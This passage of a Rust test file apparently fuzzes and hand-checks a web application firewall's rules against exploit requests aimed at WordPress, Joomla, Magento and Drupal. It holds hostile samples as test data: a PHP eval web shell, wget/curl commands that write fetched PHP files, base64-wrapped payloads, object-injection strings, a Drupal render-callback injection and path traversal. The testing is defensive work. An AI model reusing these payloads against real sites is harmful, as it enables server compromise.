    let v = pick(g, &["1", "1^2", "((9).(1)^(2).(3))(4)", "(1)(2)", "(1).(2)", "(1)./**/1", "f/**/(1)", "((1)..(2)|1)(3)", "a (b) (c)", "1|2", "1&2", "(1^2).(3)(4)", "(((1).(1))^1)()", "x (1.5) y", "/*(*/1^1", "1/*", "((((1).(2)^(3).(4))))(5)",
        "<b>(1).(2)^3)(4)", "(1)-(2)", "[(1).(2)&(3)](4)", "(1).-1^2)(", "((1).-(1)^1)(1)"]);
    all.push(f(name, v));
    fill(g, &mut r, all);
    cut(g, &mut r, 10);
    r
}

fn dropper(g: &Gen) -> Req {
    let mut r = req(g, &["POST", "GET"], mostly(g, &["/wp-content/plugins/x/y.php", "/wp-content/mu-plugins/z.php/a", "/a/WP-content/plugins/q.PHP"], &["/wp-content/plugins/x/", "/x.php/wp-content/plugins/a.php", "/wp-content/plugins/a.phpx", "/wp-content/themes/a.php"]));
    let mut all = vec![f(mostly(g, &["task", "Task", " task"], &["tasks", "task[]"]), mostly(g, &["download", "run", " Run\t", "DOWNLOAD"], &["runs", "list", ""]))];
    if g.next(4) > 0 {
        all.push(f(mostly(g, &["url"], &["urls", "URL"]), mostly(g, &["http://a.gr/x", " ftp://b", "x+y://"], &["a.gr", "://", "1http://a", ""])));
    }
    fill(g, &mut r, all);
    r
}

/// Base64 of a text with base64 of PHP in it, or with a command that writes a file.
fn nested(g: &Gen) -> Req {
    let code = mostly(g, &["<?php eval($_POST[1]);", "<?php\n", "<?php echo 1;"], &["<?PHP echo 1;", "a<?php x", "<?= 1 ?>"]);
    let inner = String::from_utf8(base64(code.as_bytes())).unwrap();
    let text = match g.next(8) {
        0..=3 => {
            let open = pick(g, &["", "\"", "x", "'", " ", "=", "/", "-", "\\n", ","]);
            format!("{{\"a\":[1,{open}{inner}\"]}}")
        }
        4 | 5 => {
            let c = mostly(g, &["wget http://a.gr/x -O a.php", "curl -o b.PHTML http://a", "echo 1 > x.php", "touch -r a b.php", "echo x | tee c.php"], &["wget http://a.gr/x", "echo 1 > x.txt", "touch a", "ls -la"]);
            let esc = c.replace('/', pick(g, &["/", "\\/", "\\u002f"]));
            format!("{}{esc}{}", pick(g, &["", "{\"c\":\"", "a;", "x "]), pick(g, &["", "\"}", ";"]))
        }
        6 => inner,
        _ => "a text of its own, with nothing in it".into(),
    };
    // 30 bytes make the 40 it reads
    let mut text = [&b"  "[g.next(3)..], text.as_bytes()].concat();
    text.resize(text.len().max(26 + g.next(12)), b' ');
    let mut v = base64(&text);
    match g.next(8) {
        0 => v.retain(|&c| c != b'='),
        1 => v.iter_mut().for_each(|c| *c = match *c { b'+' => b'-', b'/' => b'_', c => c }),
        2 => v = v.chunks(20).collect::<Vec<_>>().join(pick(g, &["\r\n", "\n", "\t", "\\n", "\\r\\n", " "]).as_bytes()),
        3 => v.iter_mut().filter(|c| **c == b'+').for_each(|c| *c = b' '),
        4 => v.truncate(v.len() - g.next(5)),
        5 => v.extend(pick(g, &["=", "==", "=a", " ", "\n", "!", "\r\n=="]).bytes()),
        _ => {}
    }
    let mut r = req(g, &["POST", "POST", "POST", "GET"], pick(g, &["/", "/index.php"]));
    if g.next(2) == 0 {
        fill(g, &mut r, vec![(pick(g, &["a", "data", "x[y]", "%%%%%%%%%"]).into(), v)]);
        return r;
    }
    let slashes = g.next(3) == 0;
    let v: Vec<u8> = v.into_iter().flat_map(|c| if slashes && c == b'/' { b"\\/".to_vec() } else { vec![c] }).collect();
    let (open, close) = [("{\"a\":\"", "\"}"), ("[1, \"x\",\"", "\"]"), (" {\"a\":\"{\\\"b\\\":\\\"", "\\\"}\"}"), ("{\"a\":\"", ""), ("\"", "\""), ("{\"a\":\"", " \"}"), ("{\"a\\n\":\"\\\\n\",\"b\":\"", "\"}")][g.next(7)];
    r.body = [open.as_bytes(), &v, close.as_bytes()].concat();
    let ct = pick(g, &["application/json", "application/json", "text/plain", "Application/X-JSON; a", FORM, ""]);
    r.headers.push((NAMES[0], ct.into()));
    cut(g, &mut r, 12);
    r
}

/// A string of JSON, its characters in the ways they may be written.
fn quoted(g: &Gen, s: &str) -> String {
    let way = g.next(6);
    let one = |c: char| match c {
        '"' | '\\' if g.next(4) > 0 => format!("\\{c}"),
        _ if way == 0 && g.next(4) == 0 || c == '"' || c == '\\' => format!("\\u{:04x}", c as u32),
        _ if way == 1 && g.next(8) == 0 => format!("\\u00{:02X}", c as u32),
        '/' if way == 2 => "\\/".into(),
        c => c.to_string(),
    };
    format!("\"{}\"", s.chars().map(one).collect::<String>())
}

const PARTS: [&str; 16] = ["x", "name", "directives", "0", "directives.0.name", "x.directives.0", "directives.0", "0.name", "directives..name", "directives", "name.", ".name", "directives.5e1.x.name", "", "config", "5.5"];

/// A value of a layout; `d`: how many more may stand in it.
fn layout(g: &Gen, d: usize) -> String {
    let blank = pick(g, &["", "", "", " ", "\n", "\t ", "\u{b}"]);
    let list = |of: Vec<String>, [a, b]: [&str; 2]| format!("{a}{blank}{}{b}", of.join(pick(g, &[",", ", ", ",,"])));
    match g.next(if d == 0 { 4 } else { 12 }) {
        0 => quoted(g, "call"),
        1 => pick(g, &["1", "true", "null", "call", "-5.5", "\"\"", "\"slice\"", "\"PD9waHAg\"", "\"/PD9waHAg\""]).into(),
        2 | 3 => quoted(g, pick(g, &PARTS)),
        4 | 5 => {
            let mut of = vec![format!("{}{blank}:{}", quoted(g, "name"), if g.next(4) > 0 { quoted(g, "call") } else { layout(g, d - 1) })];
            let more = format!("\"arguments\":{}", layout(g, 0));
            of.insert(g.next(2), more);
            let of = list(of, ["{", "}"]);
            format!("{{{}:[{of}]}}", quoted(g, pick(g, &["directives", "directives", "directives", "x"])))
        }
        // one given as a string
        6 | 7 => quoted(g, &format!("{blank}{}", layout(g, d - 1))),
        8 => list((0..g.next(4)).map(|_| layout(g, d - 1)).collect(), ["[", "]"]),
        _ => {
            let of = (0..g.next(4)).map(|_| format!("{}:{}", quoted(g, pick(g, &PARTS)), layout(g, d - 1)));
            list(of.collect(), ["{", pick(g, &["}", "}", "}", "]", ""])])
        }
    }
}

fn change(g: &Gen) -> String {
    let part = |_| match g.next(6) {
        0 => pick(g, &["0", "5.5", "true", "[]", "{\"a\":1}"]).to_string(),
        _ => quoted(g, pick(g, &PARTS)),
    };
    let one = |_| {
        let parts = (0..g.next(5)).map(part).collect::<Vec<_>>().join(",");
        let path = match g.next(10) {
            0 => format!("{{\"a\":{}}}", quoted(g, pick(g, &PARTS))),
            1 => quoted(g, pick(g, &PARTS)),
            2 | 3 => format!("[\"a\",\"directives\",0,\"name\"{}]", pick(g, &["", ",1", ",\"\"", ",\"x\""])),
            _ => format!("[{parts}]"),
        };
        let mut of = vec!["\"type\":\"SET\"".to_string(), format!("{}:{path}", quoted(g, "path")), format!("\"value\":{}", layout(g, 4))];
        if g.next(8) == 0 { of.swap(1, 2) }
        if g.next(8) == 0 { of.push(format!("{}:{}", quoted(g, pick(g, &["path", "name", "directives"])), layout(g, 2))) }
        format!("{{{}}}", of.join(","))
    };
    match g.next(10) {
        0 => layout(g, 4),
        1 => format!("{{\"page\":{},\"name\":\"call\"}}", layout(g, 4)),
        2 => format!("{{\"config\":{{\"a\":{},\"path\":{}}}}}", one(0), one(1)),
        _ => format!("{{{}:[{}]}}", quoted(g, pick(g, &["config", "config", "config", "config", "x"])), (0..=g.next(3)).map(one).collect::<Vec<_>>().join(",")),
    }
}

fn customizer(g: &Gen) -> Req {
    let token = |g: &Gen| format!("{}_{}_{}", pick(g, &["a1", ".a", "..b", "", "a_b"]), pick(g, &["0", "00", "42", "*0", ""]), pick(g, &["0af", "0aF ", "x", "", "a_"]));
    if g.next(3) > 0 {
        let blank = pick(g, &["", "", "", " \n", "\u{b}", ",", "\r\t"]);
        let mut json = [blank, &change(g)].concat();
        match g.next(8) {
            0 => json = json.replace("\"value\"", &format!("\"a\":\"{}{}\",\"value\"", pick(g, &["x ", "", "\\\\", "/", "\\/"]), "PD9waHAg")),
            1 => json.truncate((0..=g.next(json.len() + 1)).rev().find(|&n| json.is_char_boundary(n)).unwrap()),
            // one inside the other
            2 => {
                let mut v = "\"x\"".to_string();
                (0..14 + g.next(5)).for_each(|_| v = format!("\"{}\"", v.replace('\\', "\\u005c").replace('"', "\\u0022")));
                json = format!("{{\"a\\\\\":{v}}}");
            }
            _ => {}
        }
        let mut v = base64(json.as_bytes());
        match g.next(8) {
            0 => v.retain(|&c| c != b'='),
            1 => (0..3).for_each(|_| v.insert(g.next(v.len() + 1), b"-!=\n_"[g.next(5)])),
            2 => v.truncate(v.len() - g.next(5).min(v.len())),
            _ => {}
        }
        let mut r = req(g, &["POST"], pick(g, &["/", "/index.php", "/el"]));
        let mut all = vec![(pick(g, &["customizer", "customizer", "customizer", "Customizer", " customizer[a", "x"]).into(), v)];
        if g.next(3) == 0 { all.insert(g.next(2), f(pick(g, &["customizer_session", "customizer.session"]), &token(g))) }
        fill(g, &mut r, all);
        cut(g, &mut r, 16);
        return r;
    }
    let mut r = req(g, &["GET", "POST"], mostly(g, &["/", "/index.php"], &["/administrator/", "/a.php/administrator/", "/Administrator", "/wp-admin/x", "/x.php/wp-admin/", "/administratorx/"]));
    let mut all = vec![f(pick(g, &["p", "p", "p", "P", "p[a]", "xp"]), mostly(g, &["customizer"], &["Customizer", ".cus*tomizer", "..customizer", "customizer.", "custom-izer", "customizerx"]))];
    if g.next(2) == 0 { all.insert(g.next(2), f("option", pick(g, &["com_ajax", "COM_ajax ", ".com_ajax", "com_content"]))) }
    if g.next(4) == 0 { all.push(f("customizer_session", &token(g))) }
    fill(g, &mut r, all);
    if g.next(3) > 0 { r.headers.push(("Accept", pick(g, &["text/html,*/*", "TEXT/HTML", "*/*", ""]).into())) }
    if g.next(3) == 0 {
        let hex = "0123456789abcdefABCDEF0123456789";
        let c = pick(g, &["joomla_user_state=logged_in", "a=1; joomla_user_state=logged_in; b", "joomla_user_state=x", "{}=1", "a=1; {}=1", "a{}=1", "x{}=1", "{} =1", "g{}="]);
        r.headers.push(("Cookie", c.replace("{}", hex).into()));
    }
    r
}

fn made(g: &Gen, id: u32) -> Req {
    match id {
        329 | 333 => {
            let mut r = if g.next(4) == 0 {
                updates(g)
            } else {
                let at = pick(g, &["/", "/", "/", "/a/com_joomlaupdate/extract.php", "/com_akeeba/restore.php", "/com_joomlaupdate/x", "/administrator/components/com_joomlaupdate/finalisation.php", "/extract.php"]);
                let mut r = req(g, &["POST", "GET"], at);
                let all = vec![(pick(g, &["a", "data", "x[y]"]).into(), object(g))];
                fill(g, &mut r, all);
                r
            };
            login(g, &mut r, if id == 333 { 1 } else { 6 });
            r
        }
        338 => nested(g),
        440 => dropper(g),
        503 => admin(g),
        530 => cart(g),
        10004 => {
            let mut r = req(g, &["GET", "POST"], "/");
            let n = mostly(g, &["litespeed_hash=x", "litespeed_role=1", "litespeed_role=1; litespeed_hash=2"], &["litespeed_hash", "Litespeed_role=1", "xlitespeed_hash=1", "litespeed_roles=1"]);
            r.headers.push(("Cookie", format!("{}{n}", pick(g, &["", "a=1; ", ";", " ", "a=1 ", "a=1;\t\t"])).into()));
            r
        }
        10005 => revslider(g),
        10001..=10003 | 10014 | 10016 => kept(g, id),
        10006..=10010 | 10013 => plugin(g, id),
        10011 | 10042 => batch(g),
        10017 => pagename(g),
        10018 | 10020 => preview(g),
        10019 => strings(g),
        10021 | 10033 => odd_parts(g, id),
        10022 => endless(g),
        10024 => progress(g),
        10025 => cookies(g),
        10026 => session(g),
        10029 => fabrik(g),
        10030 => drupal(g),
        10034 => beacon(g, false),
        10035 => beacon(g, true),
        10036 => sneeit(g),
        10037 => joomla(g),
        10027 | 10028 | 10038 => magento(g, id),
        10031 => records(g),
        10041 if g.next(2) == 0 => magento(g, id),
        10039..=10041 => address(g, id),
        10043 => maths(g),
        10044 => font(g),
        10045 => customizer(g),
        _ => unreachable!(),
    }
}

/// One of a rule's, changed here and there.
fn near(g: &Gen, id: u32) -> Req {
    let mut r = made(g, id);
    if g.next(6) == 0 {
        let v = match g.next(8) {
            0 => &mut r.uri,
            1..=3 if !r.query.is_empty() => &mut r.query,
            7 if !r.headers.is_empty() => {
                let n = g.next(r.headers.len());
                &mut r.headers[n].1
            }
            _ => &mut r.body,
        };
        let at = g.next(v.len() + 1);
        match g.next(4) {
            0 if at < v.len() => _ = v.remove(at),
            1 => _ = v.splice(at..at, pick(g, &["&", "=", "%", "+", "\\", "\"", "[", "]", ";", " ", "%00", "\r\n", "--x\r\n", "/", ".", "\0", ":", "\t"]).bytes()),
            2 if at < v.len() => v[at] = g.next(256) as u8,
            _ => v.truncate(at),
        }
    }
    // to where the texts end, now and then
    if g.next(16) == 0 {
        let n = [400, 2030, 2040, 2046, 2048, 4090, 8170, 8180, 8190, 8192, 16380, 32700][g.next(12)] + g.next(8);
        let pad = [&b"yA&"[..], b"y", b"&", b" "][g.next(4)];
        let pad: Vec<u8> = pad.iter().copied().cycle().take(n).collect();
        let v = if g.next(2) == 0 { &mut r.query } else { &mut r.body };
        // in front of a field, so that it is still one
        let at = if g.next(2) == 0 { 0 } else { g.next(v.len() + 1) };
        v.splice(at..at, if at == 0 { [&pad[..], b"&"].concat() } else { pad });
        if r.is != Body::Given {
            r.body.clear();
        }
    }
    // none of these gets this far
    r.headers.iter_mut().for_each(|h| h.1.retain(|c| !b"\0\r\n".contains(c)));
    r.headers.iter_mut().for_each(|h| h.1 = h.1.trim_ascii().to_vec());
    r.headers.retain(|h| h.0 != "Content-Length" || !h.1.is_empty() && h.1.iter().all(u8::is_ascii_digit));
    r.body.truncate(32768);
    r
}

const TWICE: &str = "eyJhIjoiUEQ5d2FIQWdaWFpoYkNna1gxQlBVMVJiTVYwcE93PT0ifQ==";

#[test]
fn by_hand() {
    let s = load(&RULES.map(|r| r.1));
    let post = |uri: &str, query: &str, body: &str| Req {
        method: "POST",
        uri: uri.into(),
        query: query.into(),
        body: body.into(),
        headers: vec![("Content-Type", FORM.into()), ("Content-Length", body.len().to_string().into())],
        ..Req::default()
    };
    let changed = |json: &str| post("/", "", &format!("customizer={}", String::from_utf8(base64(json.as_bytes())).unwrap()));
    for (r, want) in [
        (post("/", "", "a=O:8:\"stdClass\":0:{}"), "329=PLAIN"),
        (post("/", "a=Tzo4OiJzdGRDbGFzcyI6MDp7fQ==", ""), "329=BASE64"),
        (post("/wp-content/plugins/a/b.php", "", "task=run"), "440=RUN"),
        (post("/", "pagename=../x", ""), "10017=ARG"),
        (post("/", "", "pagename=..%2fx"), "10017=BODY"),
        (post("/", "mail[%23post_render][]=x", ""), "10030=POST_RENDER"),
        (post("/forum/ajax/render/x", "", "pagenum=1^2"), "10043=PAGE_FIELD"),
        (post("/", "", "a=1"), ""),
        // {"a":"PD9waHAgZXZhbCgkX1BPU1RbMV0pOw=="}, as a field, in the query and in JSON
        (post("/", "", &format!("a={TWICE}")), "338=NESTED_PHP_OPENER"),
        (post("/", &format!("a={TWICE}"), ""), "338=NESTED_PHP_OPENER"),
        (post("/", &format!("{}={TWICE}", "%".repeat(30)), ""), "338=NESTED_PHP_OPENER"),
        (Req { headers: vec![("Content-Type", b"application/json".to_vec())], ..post("/", "", &format!("{{\"a\":\"{TWICE}\"}}")) }, "338=NESTED_PHP_OPENER"),
        (post("/", "", "a=d2dldCAtTyBhLnBocCBodHRwOi8vYS5nci94LnR4dA=="), "338=NESTED_SHELL_FETCH_TO_EXEC"),
        // a change of YOOtheme's customizer, whole and by its path, and the page that gives the token
        (changed(r#"{"x":{"directives":[{"name":"call"}]}}"#), "10045=CALL"),
        (changed(r#"{"config":[{"path":["a.directives.0","name"],"value":"\u0063all"}]}"#), "10045=CALL"),
        (changed(r#"{"config":[{"path":["a"],"value":"{\"directives\":[{\"name\":\"call\"}]}"}]}"#), "10045=CALL"),
        (changed(r#"{"config":[{"path":["menu"],"value":{"name":"call"}}]}"#), ""),
        // as deep as it reads, and one more: lists, and strings in strings
        (changed(&format!(r#"{{"x":{}{{"directives":[{{"name":"call"}}]"#, "[".repeat(595))), "10045=CALL"),
        (changed(&format!(r#"{{"x":{}{{"directives":[{{"name":"call"}}]"#, "[".repeat(596))), ""),
        (changed(&format!(r#"{{"x":{}}}"#, in_strings("\"x\"".into(), 16, 0))), ""),
        (changed(&format!(r#"{{"x":{}}}"#, in_strings("\"x\"".into(), 17, 0))), "10045=CALL"),
        (changed(r#"{"a":"x PD9waHAg"#), "10045=PHP"),
        (changed(r#"["x PD9waHAg"]"#), ""),
        (post("/", "", "customizer_session=a_0_b"), "10045=GUEST_TOKEN"),
        (post("/", "", "customizer_session=a_42_b"), ""),
        (post("/", "", "p=customizer"), "10045=TOKEN"),
        (post("/", "option=com_ajax&p=.custo*mizer", ""), "10045=TOKEN"),
        (Req { headers: vec![("Accept", b"text/html".to_vec())], ..post("/administrator/", "p=customizer", "") }, ""),
        (Req { headers: vec![("Accept", b"*/*".to_vec())], ..post("/administrator/", "p=customizer", "") }, "10045=TOKEN"),
        (Req { headers: vec![("Cookie", b"joomla_user_state=logged_in".to_vec())], ..post("/", "p=customizer", "") }, ""),
        (post("/wp-admin/admin.php", "p=customizer", ""), ""),
        // JSON that is no list and no object
        (post("/", "", "action=rocket_beacon&results=%22preconnect%22"), "10035=UNPARSED!22707265636f6e6e65637422"),
        // the quote that closes a key opens the next
        (post("/wp-json/batch/v1", "", "{\"path\"path\":\"//:\"}"), "10011=PATH_CONFUSION"),
        (post("/wp-json/batch/v1", "", "{\"requests\"requests\":[{\"requests\"requests\":["), "10011=NESTED"),
        // a body of a type PHP reads no parts of, which the rules on uploads look into anyway
        (Req { headers: vec![("Content-Type", b"multipart/form-data%; boundary=x".to_vec())],
               ..post("/wp-content/plugins/simple-file-list/ee-upload-engine.php", "",
                      "--x\r\nContent-Disposition: form-data; name=\"a\"; filename=\"a.png\"\r\n\r\n<? @$_GET[1]\r\n--x--") },
         "10001=UPLOAD_PHP"),
        // a text that ends where a name of it would go on
        (Req { headers: vec![("Content-Type", XML.into())], ..post("/rest/V1/orders", "", "<!doctype a public") }, ""),
        (Req { headers: vec![("Content-Type", XML.into())], ..post("/rest/V1/orders", "", "<!doctype a public ''") }, ""),
        (Req { headers: vec![("Content-Type", XML.into())], ..post("/rest/V1/orders", "", "<!doctype a public '' '") }, "10038=XML_DTD"),
        (Req { headers: vec![("Content-Type", XML.into())], ..post("/rest/V1/orders", "", "<!doctype a system") }, ""),
    ] {
        assert_eq!(told(&ask(&s, &r)), want, "{r:?}");
    }
}

fn read(hex: &str) -> Req {
    let (v, mut parts, mut at) = (lua::unhex(hex), Vec::new(), 0);
    while at < v.len() {
        let to = at + v[at..].iter().position(|&c| c == b':').unwrap();
        let end = to + 1 + std::str::from_utf8(&v[at..to]).unwrap().parse::<usize>().unwrap();
        parts.push(v[to + 1..end].to_vec());
        at = end;
    }
    let known = |l: &[&'static str], v: &[u8]| *l.iter().find(|n| n.as_bytes() == v).unwrap();
    Req {
        is: match &parts[0][..] {
            b"" => Body::Given,
            b"later" => Body::Later,
            b"unmeasured" => Body::Unmeasured,
            _ => Body::Unread,
        },
        body: parts[1].clone(),
        method: known(&METHODS, &parts[2]),
        uri: parts[3].clone(),
        raw: Some(parts[4].clone()),
        query: parts[5].clone(),
        headers: parts[6..].chunks(2).map(|h| (known(&NAMES, &h[0]), h[1].clone())).collect(),
    }
}

#[test]
fn recorded() {
    let s = load(&RULES.map(|r| r.1));
    let mut n: BTreeMap<&str, usize> = BTreeMap::new();
    for l in include_str!("fixtures/requests.tsv").lines().filter(|l| !l.starts_with('#')) {
        let (hex, want) = l.split_once('\t').unwrap();
        let r = read(hex);
        assert_eq!(told(&ask(&s, &r)), want, "{r:?}");
        want.split(' ').for_each(|w| *n.entry(w.split('!').next().unwrap()).or_default() += 1);
    }
    assert!(n.len() > 80, "{} {n:?}", n.len());
}

#[test]
fn as_the_lua_says() {
    let s = load(&RULES.map(|r| r.1));
    let alone: Vec<RuleSet> = RULES.iter().map(|r| load(&[r.1])).collect();
    let g = Gen(RefCell::new(lua::Gen(std::env::var("BODY_SEED").map_or(0x2545_f491_4f6c_dd1d, |n| n.parse().unwrap()))));
    let rounds: usize = std::env::var("BODY_ROUNDS").map_or(4_000, |n| n.parse().unwrap());
    let mut said = Vec::new();
    let mut kinds: BTreeMap<String, usize> = BTreeMap::new();
    let mut none: BTreeMap<u32, usize> = BTreeMap::new();
    let only = std::env::var("BODY_RULE").map_or(0, |n| n.parse().unwrap());
    for (id, _) in RULES.into_iter().filter(|r| only == 0 || only == r.0) {
        for i in 0..rounds {
            let r = near(&g, id);
            let a = ask(&s, &r);
            if i % 16 == 0 {
                for (rule, set) in RULES.iter().zip(&alone) {
                    let of = |a: &Answer| a.hits.iter().find(|h| h.id == rule.0).map(|h| (h.tag.clone(), h.offset, h.number, h.value.clone()));
                    assert_eq!(of(&ask(set, &r)), of(&a), "{} alone: {r:?}", rule.0);
                }
            }
            let t = told(&a);
            t.split(' ').filter(|w| !w.is_empty()).for_each(|w| *kinds.entry(w.split('!').next().unwrap().into()).or_default() += 1);
            if !t.contains(&format!("{id}=")) {
                *none.entry(id).or_default() += 1;
            }
            said.push((id, r, t));
        }
    }
    let seen = |id: u32| kinds.iter().filter(|(k, _)| k.starts_with(&format!("{id}="))).map(|k| k.1).sum::<usize>();
    let few: Vec<_> = RULES.iter().filter(|r| seen(r.0) * 10 < rounds || none.get(&r.0).is_none_or(|n| n * 8 < rounds)).map(|r| r.0).collect();
    if std::env::var("BODY_ROUNDS").is_ok() {
        eprintln!("near misses {none:?}\nhits {kinds:#?}");
    }

    // `BODY_AT=<n>`: that one alone, whole
    if let Ok(n) = std::env::var("BODY_AT") {
        let (_, r, t) = said.swap_remove(n.parse().unwrap());
        eprintln!("{t}: {r:?}\n{}", r.body.escape_ascii());
        said = vec![(only, r, t)];
    }
    let q: Vec<(&str, Vec<u8>)> = said.iter().map(|(_, r, _)| ("requests", sent(r))).collect();
    let Some(lua) = lua::ask(&q) else { return };
    let fix = |s: &str| if s == "nil" { String::new() } else { s.to_string() };
    let wrong: Vec<_> = said.iter().zip(&lua).filter(|((_, _, t), l)| *t != fix(l)).collect();
    let mut shown: BTreeMap<u32, usize> = BTreeMap::new();
    for ((id, r, t), l) in &wrong {
        eprintln!("at {}", said.iter().position(|s| std::ptr::eq(&s.1, r)).unwrap());
        let n = shown.entry(*id).or_default();
        *n += 1;
        if *n <= 4 {
            eprintln!("{id}: [{t}], the Lua [{l}]: {r:?}");
        }
    }
    assert!(wrong.is_empty(), "{} of {}: {shown:?}", wrong.len(), said.len());
    assert!(only != 0 || few.is_empty(), "{few:?}: {none:?} {kinds:?}");
    if std::env::var("CFM_WAF_LUA_RECORD").is_ok() {
        let mut f = String::from(
            "# A request in hex (what is said of its body, its body, method, path, path as sent, query,\n\
             # and each header's name and value, each behind its length and a `:`), what CFM's Lua says of\n\
             # it: the tag, `/1` where it says more, a value in hex. Written by tests/requests.rs\n\
             # (CFM_WAF_LUA_RECORD=1).\n",
        );
        // CFM's tests hold the rules it ships to these
        RULES.iter().for_each(|r| f.push_str(&format!("# rule: {}\n", r.1.trim_end())));
        let mut n: BTreeMap<String, usize> = BTreeMap::new();
        for ((_, r, _), l) in said.iter().zip(&lua) {
            let key = |w: &str| w.split('!').next().unwrap().to_string();
            let new = l.split(' ').any(|w| *n.get(&key(w)).unwrap_or(&0) < if w.is_empty() { 300 } else { 10 });
            let v = sent(r);
            if new && v.len() < 700 {
                l.split(' ').for_each(|w| *n.entry(key(w)).or_default() += 1);
                f.push_str(&format!("{}\t{l}\n", lua::hex(&v)));
            }
        }
        std::fs::write(concat!(env!("CARGO_MANIFEST_DIR"), "/tests/fixtures/requests.tsv"), f).unwrap();
    }
}

/// JSON as a string in a string, so often, each in so many lists.
fn in_strings(mut v: String, levels: usize, lists: usize) -> String {
    for _ in 0..levels {
        v = format!("{}\"{}\"{}", "[".repeat(lists), v.replace('\\', "\\u005c").replace('"', "\\u0022"), "]".repeat(lists));
    }
    v
}

/// JSON in the customizer's field that costs the most to read: many small values, lists as
/// deep as it follows them, and strings in strings, all with a fifth of the budget left.
#[test]
fn dear_json() {
    let s = all_rules();
    let mut slow = (0, "");
    let deep = |v: String, levels, lists| format!("{{\"a\\\\\":{}}}", in_strings(v, levels, lists));
    let of = |start: &str, word: &str| format!("{start}{}", word.repeat(24_000 / word.len()));
    let texts = [
        ("literals", of("{\"a\\\\\":[", "1,")), ("strings", of("{\"a\\\\\":[", "\"\"")), ("lists", of("{\"a\\\\\":[", "[]")), ("open", of("{\"a\\\\\":", "[")),
        ("objects", of("{\"a\\\\\":[", "{\"name\":\"calx\"}")), ("escapes", of("{\"a\":\"", "\\n")), ("texts", of("{\"a\\\\\":[", "\"[\",")),
        ("parts", of("{\"config\":[{\"path\":[\"\\\\", ".")), ("changes", of("{\"config\\\\\":[", "{\"path\":{},\"b\":\"[\"}")), ("names", of("{", "\"a\\\\\":1,")),
        ("one in the other", deep("\"x\"".into(), 11, 0)), ("lists in them", deep("1".into(), 9, 500)), ("a list in each", deep(of("[", "\"[\","), 2, 0)),
        ("deep lists", of("{\"a\\\\\":[", &format!("{}{},", "[".repeat(597), "]".repeat(597)))),
        ("blanks", of("{\"a\\\\\"", " ")), ("openers", of("{\"a\\\\\"", "PD9waHA")),
    ];
    for (what, json) in &texts {
        let v = base64(&json.as_bytes()[..json.len().min(24_000)]);
        let body = [b"p=customizer&customizer=", &v[..]].concat();
        let headers: [(&[u8], &[u8]); 1] = [(b"Content-Type", FORM.as_bytes())];
        let q = Asked { method: b"POST", uri: Some(b"/"), raw_uri: Some(b"/"), query: Some(b"p=customizer"), body: Some(&body), body_budget: 32_768, headers: &headers, ..Asked::default() };
        let from = std::time::Instant::now();
        let a = s.ask_within(&q, cfm_waf::request::BUDGET / 5 * 4);
        slow = slow.max((from.elapsed().as_micros(), what));
        assert!(a.unread.is_empty() && a.faults.is_empty(), "{what}: {a:?}");
        assert!(a.hits.iter().any(|h| h.id == 10045), "{what}: {a:?}");
    }
    eprintln!("the slowest: {slow:?}");
    assert!(slow.0 < 250_000, "{slow:?}");
}

/// What those that read a text more than once might stumble on.
const WORDS: &[&str] = &[
    "a", "&", "=", "%", "%25", "&a=", "&a[", "[", "]", "&pagename=../", "&pagename", "name=", "name=pagename\n\n", "--x\r\n", "\n\n", "\r\n--x\r\nContent-Disposition: form-data; name=\"a\"\r\n\r\n",
    "--x\nContent-Disposition: name=results\n\n", "\n--x\nContent-Disposition: name=a; filename=\"\"\n\n", "Tzo4Oi", "O:1:", "zo", "O:8:\"stdClass\":0:{}", "&instance=Tzo4OiJzdGRDbGFzcyI6MDp7fQ==",
    "\"path\":\"//:", "\"path\":\"\\\"", "&requests[0][path]=//:", "\"requests\":[", "author_exclude=1&", "author_exclude", "path\"", "[#post_render]", "&destination=[%23post_render", "&a={\"#region_callback\"", "\\u0023",
    "\\u0050", "{\"#x\":", "region_callback post render access lazy builder pre ", "&results={\"preload_fonts\":[\"x\"]}", "%5B", "%22%2C", "%5C%5C", "%250a", "\"x\",", "{\"a\":", "\\", "%0a", "&x=(1).(2)^", "(((((", "))))))",
    "/*", "/**/", ".(", "&pagenum=1^1", "&a[pagenum]=^", "](", "[eval]", "&a[eval]=0", "&callback=system", "&action=x", "&add-to-cart=1", "&amp;public", "&utm_source=<b ", "<b onx", "on", "\"on", "srcdoc", "&#x6a;", "&rest_route=/wp/v2/users/1",
    "<a b=", "<", "< ", "<a:b c:type=\"", ":type=\"map", "<!doctype ", "<!doctype a public\"\"", "<!DOCTYPE a ", "<!", "&#", "&#x3c;!", "&lt;", "&amp;", "\\u0000", "\\u003c", "\\\"", "\\n", "\"custom_options\":", "\"\\u0063\":", "\"\"", "\"",
    "[file_info", "&a[file_info][x]=1", "&services=quoteCart", "--x\n", "--x\na: b\n\n", "--x\nContent-Disposition: a\n", "--x\nContent-Disposition: a; filename=\"a.php\"\n\n", "--x\nContent-Disposition: a; name=\"a[\"; filename=sess_\n\nO:1",
    "PK\u{3}\u{4}", "PK\u{1}\u{2}", "a.ph", "o:", "o%3a1", "\0\u{8}", "\u{1}\u{1}\0\u{1}\0\u{8}\0\0\0\u{1}", "\u{b}\u{1}REMOTE_ADDR", "name='image_jpg'", "$_get<?", "filename=a.php\r\n", "/v1/carts/", "/rest/", "/soap", "/",
    "<methodName>", "<methodName/>", "<a ''", "\"pwd\"", "&#x3c;", "<![CDATA[]]>", "&pwd=",
    "a=UEQ5d2FIQWdaWFpoYkNna1gxQlBVMVJiTVYwcE93PT0gUEQ5d2FI&", "O3dnZXQgLU8gYS5waHAg", "\"O3dnZXQgLU8gYS5waCAgO3dnZXQgLU8gYS5waCAgO3RvdWNoIC1kIGEg\"", "O2VjaG8gPiBh", "\"QUFBQUFB", "QUFB",
];

/// Every rule CFM has on a request.
fn all_rules() -> RuleSet {
    let dir = format!("{}/tests/fixtures", env!("CARGO_MANIFEST_DIR"));
    let files = std::fs::read_dir(&dir).unwrap().map(|f| f.unwrap().path()).filter(|f| f.extension().is_some_and(|e| e == "json"));
    let files: Vec<String> = files.map(|f| std::fs::read_to_string(f).unwrap()).filter(|r| r.contains(r#""phase": "request""#)).collect();
    let s = load(&files.iter().map(|r| &r[..]).collect::<Vec<_>>());
    assert!(s.request.len() >= 119, "{}", s.summary());
    s
}

/// A line of a request is nginx's longest at most, 64 KB, and eight of them: none makes a
/// rule read it over and over. (The budget only knows of what a check says it reads.)
#[test]
fn long_lines() {
    const LONG: usize = 65_000;
    const PRINTED: &str = " !\"#$%&'()*+,-./09:;<=>?@AZ[\\]^_`az{|}~";
    let s = all_rules();
    let words = WORDS.iter().copied().chain((0..PRINTED.len()).map(|c| &PRINTED[c..=c]));
